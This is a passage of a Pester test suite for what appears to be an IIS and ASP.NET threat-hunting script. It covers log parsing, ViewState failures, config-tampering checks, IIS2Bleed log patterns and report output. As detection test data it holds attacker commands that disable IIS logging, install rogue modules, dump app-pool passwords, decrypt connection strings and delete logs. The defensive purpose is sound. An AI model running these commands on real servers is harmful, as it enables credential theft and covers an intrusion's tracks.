            Test-AspNetKeyRead4663 @{ ProcessName = $P; ObjectType = $T; ObjectName = '\REGISTRY\MACHINE\SOFTWARE\Microsoft\ASP.NET\4.0.30319.0\AutoGenKeys\S-1-5-82-1'; AccessList = $A } | Should -Be $Hit
        }
        It 'sees a read of the pool identity''s own key under HKU' {
            Test-AspNetKeyRead4663 @{ ProcessName = 'C:\Windows\System32\reg.exe'; ObjectType = 'Key'; ObjectName = '\REGISTRY\USER\S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415\Software\Microsoft\ASP.NET\4.0.30319.0'; AccessList = '%%4432' } | Should -BeTrue
        }
        It 'pairs a carrier read with a compile in the same logon session within 10 seconds: <Case> is <N>' -ForEach @(
            @{ Case = 'same session, 3 s later'; Logon = '0x3e7'; Sec = 3; N = 1 }
            @{ Case = '12 s later'; Logon = '0x3e7'; Sec = 12; N = 0 }
            @{ Case = 'another session'; Logon = '0x999'; Sec = 3; N = 0 }
            @{ Case = 'compile before the read'; Logon = '0x3e7'; Sec = -2; N = 0 }
        ) {
            $t = [datetime]'2026-12-09T10:00:00'
            $reads = @([pscustomobject]@{ Time = $t; LogonId = '0x3e7'; Object = 'carrier'; Process = 'w3wp' })
            $writes = @([pscustomobject]@{ Time = $t.AddSeconds($Sec); LogonId = $Logon; Object = 'App_Web_x.dll'; Process = 'vbc' })
            @(Find-CarrierThenCompile $reads $writes).Count | Should -Be $N
        }
    }

    Context '#11 HTTPERR and archived logs (Microsoft Learn, OffSeq)' {
        BeforeAll {
            $script:Hdr = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip sc-status sc-substatus sc-win32-status'
            $script:Line = '2026-12-09 10:00:01 10.0.0.5 GET /x/default.aspx - 80 38.107.226.234 500 0 0'
        }
        It 'puts HTTPERR in the folder ErrorLoggingDir names: <Dir>' -ForEach @(
            @{ Dir = ''; Want = { "$env:windir\System32\LogFiles\HTTPERR" } }
            @{ Dir = 'D:\Logs'; Want = { 'D:\Logs\HTTPERR' } }
            @{ Dir = '%SystemRoot%\Logs'; Want = { "$env:SystemRoot\Logs\HTTPERR" } }
        ) {
            Get-HttpErrDir $Dir | Should -Be (& $Want)
        }
        It 'lists .gz and .zip logs next to .log' {
            $root = Join-Path $TestDrive 'logs-ext'; New-Item -ItemType Directory $root | Out-Null
            foreach ($n in 'u_ex261209.log', 'u_ex261208.log.gz', 'old.zip', 'notes.txt') { Set-Content -LiteralPath (Join-Path $root $n) -Value 'x' }
            @((Get-BoundedFiles $root $LogExtensions).Files.Name | Sort-Object) | Should -Be @('old.zip', 'u_ex261208.log.gz', 'u_ex261209.log')
        }
        It 'reads a .gz log in memory' {
            $p = Join-Path $TestDrive 'u_ex261209.log.gz'
            $fs = [IO.File]::Create($p); $gz = [IO.Compression.GZipStream]::new($fs, [IO.Compression.CompressionMode]::Compress)
            $w = [IO.StreamWriter]::new($gz); $w.WriteLine($Hdr); $w.WriteLine($Line); $w.Dispose()
            $r = @(ConvertFrom-W3CLogFile $p)
            $r.Count | Should -Be 1
            $r[0].ClientIp | Should -Be '38.107.226.234'
        }
        It 'reads each .log entry of a .zip in memory' {
            $p = Join-Path $TestDrive 'logs.zip'
            $z = [IO.Compression.ZipFile]::Open($p, [IO.Compression.ZipArchiveMode]::Create)
            foreach ($n in 'W3SVC1/u_ex261209.log', 'httperr1.log', 'readme.txt') {
                $w = [IO.StreamWriter]::new($z.CreateEntry($n).Open()); $w.WriteLine($Hdr); $w.WriteLine($Line); $w.Dispose()
            }
            $z.Dispose()
            $items = @(Expand-LogArchive (Get-Item -LiteralPath $p))
            @($items.Name | Sort-Object) | Should -Be @('httperr1.log', 'u_ex261209.log')
            $w3c = $items | Where-Object Name -eq 'u_ex261209.log'
            $w3c.FullName | Should -Be "$p|W3SVC1/u_ex261209.log"
            $r = @(ConvertFrom-W3CLogFile $w3c.FullName)
            $r.Count | Should -Be 1
            $r[0].SourceFile | Should -Be "$p|W3SVC1/u_ex261209.log"
        }
        It 'passes a plain log through unchanged' {
            $f = Get-Item -LiteralPath (Join-Path $TestDrive 'u_ex261209.log.gz')
            (Expand-LogArchive $f).FullName | Should -Be $f.FullName
        }
        It 'records an unreadable archive instead of failing' {
            $p = Join-Path $TestDrive 'broken.zip'; Set-Content -LiteralPath $p -Value 'not a zip'
            $before = $LogReadIssues.Count
            { Expand-LogArchive (Get-Item -LiteralPath $p) } | Should -Not -Throw
            $LogReadIssues.Count | Should -Be ($before + 1)
        }
    }

    Context '#17 event 1316 grouped by source address (Elastic)' {
        BeforeAll {
            $script:T0 = [datetime]'2026-12-10T08:00:00'
            function New-Fail([string]$Ip, [double]$Hours) { [pscustomobject]@{ Ip = $Ip; Time = $T0.AddHours($Hours) } }
        }
        It 'gives one row per address with count, first and last' {
            $r = @(Group-ViewStateFailures @((New-Fail '203.0.113.7' 1), (New-Fail '203.0.113.7' 3), (New-Fail '203.0.113.7' 2)) $null)
            $r.Count | Should -Be 1
            $r[0].Count | Should -Be 3
            $r[0].First | Should -Be $T0.AddHours(1)
            $r[0].Last | Should -Be $T0.AddHours(3)
            $r[0].Severity | Should -Be 'Medium'
        }
        It 'rates a listed address Medium and marks it, also right after a key change' {
            # A rejected ViewState is an attempt: the sender's address does not show that anything ran.
            $r = (@(Group-ViewStateFailures @(New-Fail '38.107.226.234' 1) $T0))[0]
            $r.Severity | Should -Be 'Medium'
            $r.Listed | Should -BeTrue
            (@(Group-ViewStateFailures @(New-Fail '203.0.113.7' 1) $null))[0].Listed | Should -BeFalse
        }
        It 'rates failures within 24 hours after a key change Info, and later ones Medium: <Case>' -ForEach @(
            @{ Case = 'all within 24 h'; H = @(1, 5); Sev = 'Info' }
            @{ Case = 'still failing after 24 h'; H = @(1, 30); Sev = 'Medium' }
            @{ Case = 'before the change'; H = @(-2, 1); Sev = 'Medium' }
        ) {
            $ev = @($H | ForEach-Object { New-Fail '203.0.113.9' $_ })
            (@(Group-ViewStateFailures $ev $T0))[0].Severity | Should -Be $Sev
        }
    }
}

Describe '2.4.1 exposure, IIS tampering and IIS2Bleed' {
    Context '#12 Microsoft workaround settings (Microsoft Security blog, 2026-12-11)' {
        It 'finds <Case>' -ForEach @(
            @{ Case = 'the switch in AppContextSwitchOverrides'; App = $false; Want = 'Switch.System.IO.UseLegacyPathHandling is true'
                Xml = '<configuration><runtime><AppContextSwitchOverrides value="Switch.System.Other=false; Switch.System.IO.UseLegacyPathHandling=true" /></runtime></configuration>' }
            @{ Case = 'the switch as an appSettings key'; App = $false; Want = 'Switch.System.IO.UseLegacyPathHandling is true'
                Xml = '<configuration><appSettings><add value="True" key="AppContext.SetSwitch:Switch.System.IO.UseLegacyPathHandling" /></appSettings></configuration>' }
            @{ Case = 'an old targetFramework'; App = $true; Want = 'httpRuntime targetFramework 4.5 is below 4.6.2'
                Xml = '<configuration><system.web><httpRuntime targetFramework="4.5" /></system.web></configuration>' }
            @{ Case = 'urlLinePragmas'; App = $false; Want = 'urlLinePragmas is true'
                Xml = '<configuration><location path="shop"><system.web><compilation debug="false" urlLinePragmas="true" /></system.web></location></configuration>' }
            @{ Case = 'an application root without targetFramework'; App = $true; Want = 'no httpRuntime targetFramework'
                Xml = '<configuration><system.web><compilation targetFramework="4.8" /></system.web></configuration>' }
            @{ Case = 'an old targetFramework in a config with the 2005 default namespace'; App = $true; Want = 'httpRuntime targetFramework 4.0 is below 4.6.2'
                Xml = '<configuration xmlns="http://schemas.microsoft.com/.NetConfiguration/v2.0"><system.web><httpRuntime targetFramework="4.0" /></system.web></configuration>' }
        ) {
            @(Get-WorkaroundGaps $Xml $App) | Should -Contain $Want
        }
        It 'leaves a hardened or unrelated config alone: <Case>' -ForEach @(
            @{ Case = 'targetFramework 4.8'; App = $true; Xml = '<configuration><system.web><httpRuntime targetFramework="4.8" /><compilation urlLinePragmas="false" /></system.web></configuration>' }
            @{ Case = 'old targetFramework, switch set to false'; App = $true; Xml = '<configuration><appSettings><add key="AppContext.SetSwitch:Switch.System.IO.UseLegacyPathHandling" value="false" /></appSettings><system.web><httpRuntime targetFramework="4.5" /></system.web></configuration>' }
            @{ Case = 'no targetFramework below an application root'; App = $false; Xml = '<configuration><system.web><pages /></system.web></configuration>' }
            @{ Case = 'not XML'; App = $true; Xml = 'not a config file' }
        ) {
            @(Get-WorkaroundGaps $Xml $App).Count | Should -Be 0
        }
        It 'sees LinePragmas="true" in a page directive only' {
            Test-LinePragmasDirective '<%@ Page Language="C#" LinePragmas="true" AutoEventWireup="true" %>' | Should -BeTrue
            Test-LinePragmasDirective "<%@ Control linepragmas='True' %>" | Should -BeTrue
            Test-LinePragmasDirective '<%@ Page Language="C#" LinePragmas="false" %>' | Should -BeFalse
            Test-LinePragmasDirective '<p>LinePragmas="true" in the text</p>' | Should -BeFalse
        }
        It 'sees a Defender exclusion that covers the compile folder: <Excl> is <Hit>' -ForEach @(
            @{ Excl = 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files'; Hit = $true }
            @{ Excl = 'C:\Windows\Microsoft.NET\'; Hit = $true }
            @{ Excl = 'C:\Windows\Microsoft.NET\Framework64\*\Temporary ASP.NET Files'; Hit = $true }
            @{ Excl = 'C:\Windows\Microsoft.NET\Framework\v4.0.30319'; Hit = $false }
            @{ Excl = 'C:\inetpub\logs'; Hit = $false }
        ) {
            Test-ExclusionCovers $Excl 'C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Temporary ASP.NET Files' | Should -Be $Hit
        }
    }

    Context '#13 IIS configuration state (SigmaHQ, Elastic, Microsoft 2022)' {
        BeforeAll {
            $script:Ahc = @'
<configuration>
  <system.applicationHost>
    <sites>
      <siteDefaults><logFile directory="%SystemDrive%\inetpub\logs\LogFiles" /></siteDefaults>
      <site name="Shop" id="2"><logFile enabled="false" /></site>
      <site name="Default Web Site" id="1"><logFile directory="D:\Logs" /></site>
    </sites>
  </system.applicationHost>
  <system.webServer>
    <isapiFilters>
      <filter name="ASP.Net_4.0_64bit" path="%windir%\Microsoft.NET\Framework64\v4.0.30319\aspnet_filter.dll" />
      <filter name="Helper" path="D:\Tools\helper.dll" />
    </isapiFilters>
    <modules>
      <add name="FormsAuthentication" type="System.Web.Security.FormsAuthenticationModule" />
      <add name="StaticFileModule" />
    </modules>
    <handlers>
      <add name="StaticFile" path="*" verb="*" modules="StaticFileModule,DefaultDocumentModule" />
      <add name="ImageProxy" path="*.png" verb="GET" type="Contoso.ImageHandler, Contoso" />
    </handlers>
  </system.webServer>
  <location path="Shop">
    <system.webServer>
      <httpLogging dontLog="true" />
      <modules><add name="Helper" type="Helper.Module, Helper" /></modules>
    </system.webServer>
  </location>
</configuration>
'@
        }
        It 'reports <Check> as <Sev>' -ForEach @(
            @{ Check = 'IIS logging switched off'; Sev = 'Medium'; Detail = 'Shop' }
            @{ Check = 'IIS site log switched off'; Sev = 'Medium'; Detail = 'Shop' }
            @{ Check = 'ISAPI filter outside Windows'; Sev = 'Medium'; Detail = 'D:\Tools\helper.dll' }
            @{ Check = 'Handler for image or static files'; Sev = 'Medium'; Detail = '*.png' }
            @{ Check = 'IIS managed module (not Microsoft)'; Sev = 'Info'; Detail = 'Helper.Module' }
        ) {
            $r = @(Get-IisConfigTampering $Ahc $false | Where-Object Check -eq $Check)
            $r.Count | Should -Be 1
            $r[0].Severity | Should -Be $Sev
            $r[0].Detail | Should -BeLike "*$Detail*"
        }
        It 'raises logging switched off and new modules when the file changed in the window' {
            $r = @(Get-IisConfigTampering $Ahc $true)
            ($r | Where-Object Check -eq 'IIS logging switched off').Severity | Should -Be 'High'
            ($r | Where-Object Check -eq 'IIS managed module (not Microsoft)').Severity | Should -Be 'Medium'
        }
        It 'leaves the built-in parts alone' {
            $r = @(Get-IisConfigTampering $Ahc $false)
            $r.Detail -join ' ' | Should -Not -Match 'aspnet_filter|FormsAuthentication|StaticFile'
            @(Get-IisConfigTampering 'not xml' $true).Count | Should -Be 0
        }
        It 'switches off logging for every site through siteDefaults' {
            $x = '<configuration><system.applicationHost><sites><siteDefaults><logFile enabled="false" /></siteDefaults></sites></system.applicationHost></configuration>'
            (@(Get-IisConfigTampering $x $false))[0].Detail | Should -BeLike '*all sites*'
        }
        It 'reads a web.config with the 2005 default namespace' {
            $x = '<configuration xmlns="http://schemas.microsoft.com/.NetConfiguration/v2.0"><system.webServer><httpLogging dontLog="true" /></system.webServer></configuration>'
            (@(Get-IisConfigTampering $x $false)).Check | Should -Be 'IIS logging switched off'
        }
        It 'rates IIS configuration event 29: <Case>' -ForEach @(
            @{ Case = 'logging switched off'; Cfg = '/system.webServer/httpLogging/@dontLog'; New = 'true'; Sev = 'High' }
            @{ Case = 'a new module'; Cfg = '/system.webServer/modules/add[@name="ProxyShell"]'; New = 'ProxyShell'; Sev = 'Medium' }
            @{ Case = 'a module removed'; Cfg = '/system.webServer/modules/remove[@name="X"]'; New = ''; Sev = 'Info' }
        ) {
            (Get-IisConfigEventRating @{ Configuration = $Cfg; NewValue = $New }).Sev | Should -Be $Sev
        }
        It 'ignores built-in modules and other changes in event 29' {
            Get-IisConfigEventRating @{ Configuration = '/system.webServer/modules/add[@name="StaticFileModule"]'; NewValue = 'StaticFileModule' } | Should -BeNullOrEmpty
            Get-IisConfigEventRating @{ Configuration = '/system.webServer/httpLogging/@dontLog'; NewValue = 'false' } | Should -BeNullOrEmpty
            Get-IisConfigEventRating @{ Configuration = '/system.webServer/defaultDocument/@enabled'; NewValue = 'true' } | Should -BeNullOrEmpty
        }
    }

    Context '#13 IIS tampering commands (NEM-IIS-003)' {
        It 'matches <Cat>: <Cmd>' -ForEach @(
            @{ Cat = 'IIS logging switched off'; Cmd = 'C:\Windows\System32\inetsrv\appcmd.exe set config /section:httplogging /dontLog:True' }
            @{ Cat = 'IIS logging switched off'; Cmd = 'Set-WebConfigurationProperty -PSPath IIS:\ -Filter system.webServer/httpLogging -Name dontLog -Value $true' }
            @{ Cat = 'IIS module or GAC install'; Cmd = 'appcmd.exe install module /name:ProxyShell /image:C:\Windows\Temp\p.dll' }
            @{ Cat = 'IIS module or GAC install'; Cmd = '"C:\Tools\gacutil.exe" /I C:\Windows\Temp\Mod.dll' }
            @{ Cat = 'IIS module or GAC install'; Cmd = '[System.EnterpriseServices.Internal.Publish]::new().GacInstall("C:\x\Mod.dll")' }
            @{ Cat = 'IIS module or GAC install'; Cmd = 'New-WebGlobalModule -Name Helper -Image C:\x\h.dll' }
            @{ Cat = 'IIS credential dump'; Cmd = 'appcmd list apppool /text:*' }
            @{ Cat = 'IIS credential dump'; Cmd = 'appcmd.exe list apppool "Shop" /text:processModel.password' }
            @{ Cat = 'IIS credential dump'; Cmd = 'aspnet_regiis.exe -pdf "connectionStrings" "C:\inetpub\wwwroot"' }
            @{ Cat = 'IIS log deletion'; Cmd = 'cmd /c del /q C:\inetpub\logs\LogFiles\W3SVC1\*.log' }
            @{ Cat = 'IIS log deletion'; Cmd = 'Remove-Item -Recurse C:\Windows\System32\LogFiles\HTTPERR\*' }
        ) {
            $Cmd | Should -Match $Harvest[$Cat]
            $HarvestRuleIds[$Cat] | Should -Be 'NEM-IIS-003'
        }
        It 'does not match routine IIS commands: <Cmd>' -ForEach @(
            @{ Cmd = 'appcmd.exe list apppool' }
            @{ Cmd = 'appcmd set config /section:httplogging /dontLog:False' }
            @{ Cmd = 'appcmd list site' }
            @{ Cmd = 'Get-ChildItem C:\inetpub\logs\LogFiles' }
        ) {
            foreach ($c in 'IIS logging switched off', 'IIS module or GAC install', 'IIS credential dump', 'IIS log deletion') { $Cmd | Should -Not -Match $Harvest[$c] }
        }
        It 'rates logging switched off High from any parent, the rest Medium unless w3wp.exe started them' {
            Get-HarvestSeverity 'IIS logging switched off' $false | Should -Be 'High'
            Get-HarvestSeverity 'IIS module or GAC install' $false | Should -Be 'Medium'
            Get-HarvestSeverity 'IIS log deletion' $true | Should -Be 'High'
        }
    }

    Context '#14 IIS2Bleed short-name 404 and 206 range read (Elastic, Talos)' {
        BeforeAll {
            $script:BleedHdr = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port c-ip cs(User-Agent) sc-status sc-substatus sc-win32-status time-taken'
            function New-BleedLog([string[]]$Lines) {
                $p = Join-Path $TestDrive ("bleed{0}.log" -f [guid]::NewGuid().ToString('N'))
                Set-Content -LiteralPath $p -Value (@($BleedHdr) + $Lines)
                Get-Item -LiteralPath $p
            }
        }
        BeforeEach { $Captured.Clear() }
        It 'reports one row for a short-name 404 and a 206 with Win32 998 from one client within 30 s: <Case>' -ForEach @(
            @{ Case = '404 first'; L = @('2026-12-10 10:00:00 10.0.0.5 GET /WEB~1.CON - 443 203.0.113.9 - 404 0 0 3', '2026-12-10 10:00:05 10.0.0.5 GET /img/logo.png - 443 203.0.113.9 - 206 0 998 4', '2026-12-10 10:00:06 10.0.0.5 GET /img/a.png - 443 203.0.113.9 - 206 0 998 4') }
            @{ Case = '206 first'; L = @('2026-12-10 10:00:00 10.0.0.5 GET /img/logo.png - 443 203.0.113.9 - 206 0 998 4', '2026-12-10 10:00:20 10.0.0.5 GET /web~1.con - 443 203.0.113.9 - 404 0 0 3') }
        ) {
            Invoke-IisLogScan -Files @(New-BleedLog $L) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
            $hit = @($Captured | Where-Object RuleId -eq 'NEM-HTTP-009')
            $hit.Count | Should -Be 1
            $hit[0].Severity | Should -Be 'Medium'
            $hit[0].EvidenceType | Should -Be 'ExploitationAttempt'
            $hit[0].Detail | Should -BeLike '*203.0.113.9*'
        }
        It 'stays quiet for <Case>' -ForEach @(
            @{ Case = 'more than 30 s apart'; L = @('2026-12-10 10:00:00 10.0.0.5 GET /WEB~1.CON - 443 203.0.113.9 - 404 0 0 3', '2026-12-10 10:00:45 10.0.0.5 GET /img/logo.png - 443 203.0.113.9 - 206 0 998 4') }
            @{ Case = 'two clients'; L = @('2026-12-10 10:00:00 10.0.0.5 GET /WEB~1.CON - 443 203.0.113.9 - 404 0 0 3', '2026-12-10 10:00:05 10.0.0.5 GET /img/logo.png - 443 198.51.100.7 - 206 0 998 4') }
            @{ Case = 'a normal range read'; L = @('2026-12-10 10:00:00 10.0.0.5 GET /WEB~1.CON - 443 203.0.113.9 - 404 0 0 3', '2026-12-10 10:00:05 10.0.0.5 GET /video.mp4 - 443 203.0.113.9 - 206 0 0 4') }
            @{ Case = 'no short name'; L = @('2026-12-10 10:00:00 10.0.0.5 GET /web.config - 443 203.0.113.9 - 404 0 0 3', '2026-12-10 10:00:05 10.0.0.5 GET /img/logo.png - 443 203.0.113.9 - 206 0 998 4') }
        ) {
            Invoke-IisLogScan -Files @(New-BleedLog $L) -Since ([datetime]'2026-01-01') -Staged @() | Out-Null
            @($Captured | Where-Object RuleId -eq 'NEM-HTTP-009').Count | Should -Be 0
        }
    }
}

Describe '2.5.0 fleet output and run control' {
    BeforeAll {
        $script:Ast250 = [System.Management.Automation.Language.Parser]::ParseFile($ScriptPath, [ref]$null, [ref]$null)
        # A function of the script outside the dot-sourced region, by name.
        function Get-ScriptFunctionText([string]$Name) {
            $f = $script:Ast250.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq $Name }, $true)
            if (-not $f) { throw "function $Name not found in the script" }
            $f.Extent.Text
        }
        $script:Row250 = [pscustomobject]@{ Severity = 'Medium'; Check = 'c'; Detail = "line one`nline two"; EvidenceType = 'Context'; Confidence = 'Low'; RuleId = 'NEM-HTTP-005'; TimestampUTC = ''; SourceFile = ''; SourceLineNumber = ''; SourceIP = ''; HttpMethod = ''; HttpStatus = ''; MatchedIndicators = ''; CorrelationId = ''; RecommendedAction = 'review'; Host = 'H'; Tool = 'T' }
        $script:Run250 = try { New-RunInfo -Version '2.5.0' -RunId 'run-1' -Start ([datetime]::new(2026, 12, 12, 9, 0, 0, [DateTimeKind]::Utc)) -End ([datetime]::new(2026, 12, 12, 9, 7, 30, [DateTimeKind]::Utc)) -Since ([datetime]::new(2026, 12, 8, 0, 0, 0, [DateTimeKind]::Utc)) -CatalogueAsOf '2026-12-12' } catch { $null }
    }

    Context '#18 run columns' {
        It 'writes times as UTC ISO 8601 with Z' {
            ConvertTo-UtcText ([datetime]::new(2026, 12, 8, 0, 0, 0, [DateTimeKind]::Utc)) | Should -Be '2026-12-08T00:00:00Z'
            $local = [datetime]::new(2026, 12, 8, 12, 0, 0, [DateTimeKind]::Local)
            ConvertTo-UtcText $local | Should -Be $local.ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ')
        }
        It 'holds the six run values in order' {
            @($Run250.Keys) | Should -Be @('ToolVersion', 'RunId', 'RunStartUTC', 'RunEndUTC', 'HuntSinceUTC', 'CatalogueAsOf')
            $Run250.RunEndUTC | Should -Be '2026-12-12T09:07:30Z'
            $Run250.HuntSinceUTC | Should -Be '2026-12-08T00:00:00Z'
        }
        It 'appends them after RecommendedAction and keeps the existing columns first (<Kind>)' -ForEach @(@{ Kind = 'CSV'; Csv = $true }, @{ Kind = 'JSON'; Csv = $false }) {
            $r = (Get-ReportRows @($Row250) $Csv $Run250)[0]
            $names = @($r.PSObject.Properties.Name)
            $names[0..7] | Should -Be @('Severity', 'Check', 'Detail', 'Host', 'Tool', 'EvidenceType', 'Confidence', 'RuleId')
            $names[-7..-1] | Should -Be @('RecommendedAction', 'ToolVersion', 'RunId', 'RunStartUTC', 'RunEndUTC', 'HuntSinceUTC', 'CatalogueAsOf')
            $r.RunId | Should -Be 'run-1'
            $r.CatalogueAsOf | Should -Be '2026-12-12'
        }
        It 'adds no run columns without run values' {
            @((Get-ReportRows @($Row250) $true)[0].PSObject.Properties.Name)[-1] | Should -Be 'RecommendedAction'
        }
    }

    Context '#19 summary line' {
        It 'gives <Verdict> and exit code <Code>' -ForEach @(
            @{ High = 1; Medium = 3; Exposure = 1; Gaps = @('x'); Verdict = 'High'; Code = 2 }
            @{ High = 0; Medium = 2; Exposure = 1; Gaps = @(); Verdict = 'Medium'; Code = 1 }
            @{ High = 0; Medium = 0; Exposure = 1; Gaps = @('x'); Verdict = 'Exposure'; Code = 4 }
            @{ High = 0; Medium = 0; Exposure = 0; Gaps = @('not elevated'); Verdict = 'CoverageGap'; Code = 3 }
            @{ High = 0; Medium = 0; Exposure = 0; Gaps = @(); Verdict = 'NoIndicators'; Code = 0 }
        ) {
            $c = [pscustomobject]@{ High = $High; Medium = $Medium; Exposure = $Exposure }
            $s = Get-RunSummary -Counts $c -Gaps $Gaps -Partial $false -Excluded @() -Run $Run250 -Report 'C:\IR\r.csv'
            $s.verdict | Should -Be $Verdict
            $s.exitCode | Should -Be $Code
            $s.gaps | Should -Be @($Gaps).Count
        }
        It 'is one line of JSON, verdict first and report last' {
            $c = [pscustomobject]@{ High = 0; Medium = 2; Exposure = 0 }
            $line = ConvertTo-SummaryLine (Get-RunSummary -Counts $c -Gaps @('not elevated') -Partial $true -Excluded @('NEM-HTTP-005') -Run $Run250 -Report 'C:\IR\r.csv')
            $line | Should -Not -Match "[`r`n]"
            $line | Should -Match '^\{"verdict":"Medium","exitCode":1,"high":0,"medium":2,"exposure":0,"gaps":1,"partial":true,'
            $line | Should -Match '"report":"C:\\\\IR\\\\r\.csv"\}$'
            $o = $line | ConvertFrom-Json
            @($o.excludedRules) | Should -Be @('NEM-HTTP-005')
            $o.version | Should -Be '2.5.0'
            $o.runId | Should -Be 'run-1'
        }
        It 'stays within 1,000 characters and keeps the verdict and counts' {
            $c = [pscustomobject]@{ High = 1; Medium = 0; Exposure = 0 }
            $rules = 1..60 | ForEach-Object { 'NEM-HTTP-{0:000}' -f $_ }
            $line = ConvertTo-SummaryLine (Get-RunSummary -Counts $c -Gaps @() -Partial $false -Excluded $rules -Run $Run250 -Report ('C:\' + ('d' * 900) + '\r.csv'))
            $line.Length | Should -BeLessOrEqual 1000
            $line | Should -Match '^\{"verdict":"High","exitCode":2,"high":1,'
            { $line | ConvertFrom-Json } | Should -Not -Throw
        }
    }

    Context '#21 JSON Lines' {
        It 'writes one object per line, a final summary, LF only and no BOM' {
            $p = Join-Path $TestDrive 'r.jsonl'
            $rows = Get-ReportRows @($Row250, $Row250) $false $Run250
            $c = [pscustomobject]@{ High = 0; Medium = 2; Exposure = 0 }
            $s = Get-RunSummary -Counts $c -Gaps @('not elevated') -Partial $false -Excluded @() -Run $Run250 -Report 'C:\IR\r.csv'
            Write-JsonLinesReport -Path $p -Rows $rows -Summary $s -GapNames @('not elevated')
            $bytes = [IO.File]::ReadAllBytes($p)
            ($bytes[0] -eq 0xEF -and $bytes[1] -eq 0xBB) | Should -BeFalse
            @($bytes | Where-Object { $_ -eq 13 }).Count | Should -Be 0
            $bytes[-1] | Should -Be 10
            $lines = @([IO.File]::ReadAllText($p).TrimEnd("`n") -split "`n")
            $lines.Count | Should -Be 3
            $objs = @($lines | ForEach-Object { $_ | ConvertFrom-Json })
            $objs[0].RecordType | Should -Be 'Finding'
            $lines[0] | Should -Match '^\{"RecordType":"Finding","Severity":"Medium",'
            $objs[0].Detail | Should -Be "line one`nline two"
            $objs[0].RunId | Should -Be 'run-1'
            $objs[2].RecordType | Should -Be 'Summary'
            $objs[2].verdict | Should -Be 'Medium'
            @($objs[2].coverageGaps) | Should -Be @('not elevated')
        }
    }

    Context '#22 -ExcludeRule' {
        BeforeEach { $script:ExcludedRules = @{ 'NEM-HTTP-005' = @{ High = 0; Medium = 0; Info = 0 } } }
        AfterEach { $script:ExcludedRules = @{} }
        It 'suppresses only the excluded rule and counts what it suppressed' {
            Test-SuppressedFinding 'NEM-HTTP-005' 'Medium' | Should -BeTrue
            Test-SuppressedFinding 'NEM-HTTP-005' 'High' | Should -BeTrue
            Test-SuppressedFinding 'NEM-HTTP-001' 'High' | Should -BeFalse
            Test-SuppressedFinding '' 'High' | Should -BeFalse
            $r = @(Get-ExclusionReport)
            $r.Count | Should -Be 1
            $r[0].Text | Should -Be 'NEM-HTTP-005: 2 finding(s) suppressed (1 High, 1 Medium, 0 Info)'
            $r[0].High | Should -Be 1
        }
        It 'is applied by Add-Finding before anything is recorded' {
            . ([scriptblock]::Create((Get-ScriptFunctionText 'Add-Finding')))
            $Findings = New-Object System.Collections.Generic.List[object]
            $script:MaxFindings = 20000; $script:FindingsTruncated = $false
            Add-Finding 'IIS rule NEM-HTTP-005: x' 'Medium' 'd' -RuleId 'NEM-HTTP-005' 6>$null
            Add-Finding 'IIS rule NEM-HTTP-001: x' 'Medium' 'd' -RuleId 'NEM-HTTP-001' 6>$null
            $Findings.Count | Should -Be 1
            $Findings[0].RuleId | Should -Be 'NEM-HTTP-001'
            $script:ExcludedRules['NEM-HTTP-005'].Medium | Should -Be 1
        }
        It 'accepts only well-formed rule IDs' {
            $p = $Ast250.ParamBlock.Parameters | Where-Object { $_.Name.VariablePath.UserPath -eq 'ExcludeRule' }
            $rx = ($p.Attributes | Where-Object { $_.TypeName.Name -eq 'ValidatePattern' }).PositionalArguments[0].Value
            foreach ($ok in 'NEM-HTTP-005', 'NEM-ARTEX-004', 'nem-iis-001') { $ok | Should -Match $rx }
            foreach ($bad in 'HTTP-005', 'NEM-HTTP-5', 'NEM-HTTP-005;x', 'NEM-HTTP-*') { $bad | Should -Not -Match $rx }
        }
    }

    Context '#20 64-bit relaunch' {
        BeforeAll { . ([scriptblock]::Create((Get-ScriptFunctionText 'Get-RelaunchCommand'))) }
        It 'builds a command that sets the folder, quotes values and passes the exit code' {
            $b = [ordered]@{ Since = [datetime]'2026-12-01T10:00:00'; LogPath = @('C:\l1', "C:\l'2"); Json = [switch]$true; ExitCode = [switch]$true; MaxMinutes = 8; OutDir = 'C:\IR' }
            $c = Get-RelaunchCommand "C:\a b\it's.ps1" 'C:\work dir' $b
            $c | Should -Match "^Set-Location -LiteralPath 'C:\\work dir'; & 'C:\\a b\\it''s\.ps1' "
            $c | Should -Match "-LogPath 'C:\\l1','C:\\l''2'"
            $c | Should -Match '-Json:\$true'
            $c | Should -Match '-MaxMinutes 8'
            $c | Should -Match "-Since '2026-12-01T10:00:00\.0000000'"
            $c | Should -Match '; exit \$LASTEXITCODE$'
            Get-RelaunchCommand 'C:\s.ps1' 'C:\' @{ Json = [switch]$true } | Should -Match '; exit 0$'
        }
        It 'round-trips the parameters through a real child PowerShell' -Skip:(-not (Get-Command powershell.exe -ErrorAction SilentlyContinue)) {
            $dir = Join-Path $TestDrive 'relaunch'; New-Item -ItemType Directory -Path $dir -Force | Out-Null
            $stub = Join-Path $dir "stub o'brien.ps1"
            $body = $Ast250.ParamBlock.Extent.Text + "`n" + '[pscustomobject]@{ SinceTicks = $Since.Ticks; SinceKind = [string]$Since.Kind; LogPath = @($LogPath); Json = [bool]$Json; ExcludeRule = @($ExcludeRule); MaxMinutes = $MaxMinutes; OutDir = $OutDir; Cwd = (Get-Location).Path } | ConvertTo-Json -Compress' + "`nif (`$ExitCode) { exit 7 }`n"
            [IO.File]::WriteAllText($stub, $body)
            $b = [ordered]@{ Since = [datetime]'2026-12-01T10:00:00'; LogPath = @('C:\l 1', "C:\l'2"); Json = [switch]$true; ExcludeRule = @('NEM-HTTP-005'); MaxMinutes = 8; OutDir = "C:\out 'x'"; ExitCode = [switch]$true }
            $out = & powershell.exe -NoProfile -NonInteractive -ExecutionPolicy Bypass -Command (Get-RelaunchCommand $stub $dir $b)
            $LASTEXITCODE | Should -Be 7
            $o = ($out | Select-Object -Last 1) | ConvertFrom-Json
            $o.SinceTicks | Should -Be ([datetime]'2026-12-01T10:00:00').Ticks
            $o.SinceKind | Should -Be 'Unspecified'
            @($o.LogPath) | Should -Be @('C:\l 1', "C:\l'2")
            $o.Json | Should -BeTrue
            @($o.ExcludeRule) | Should -Be @('NEM-HTTP-005')
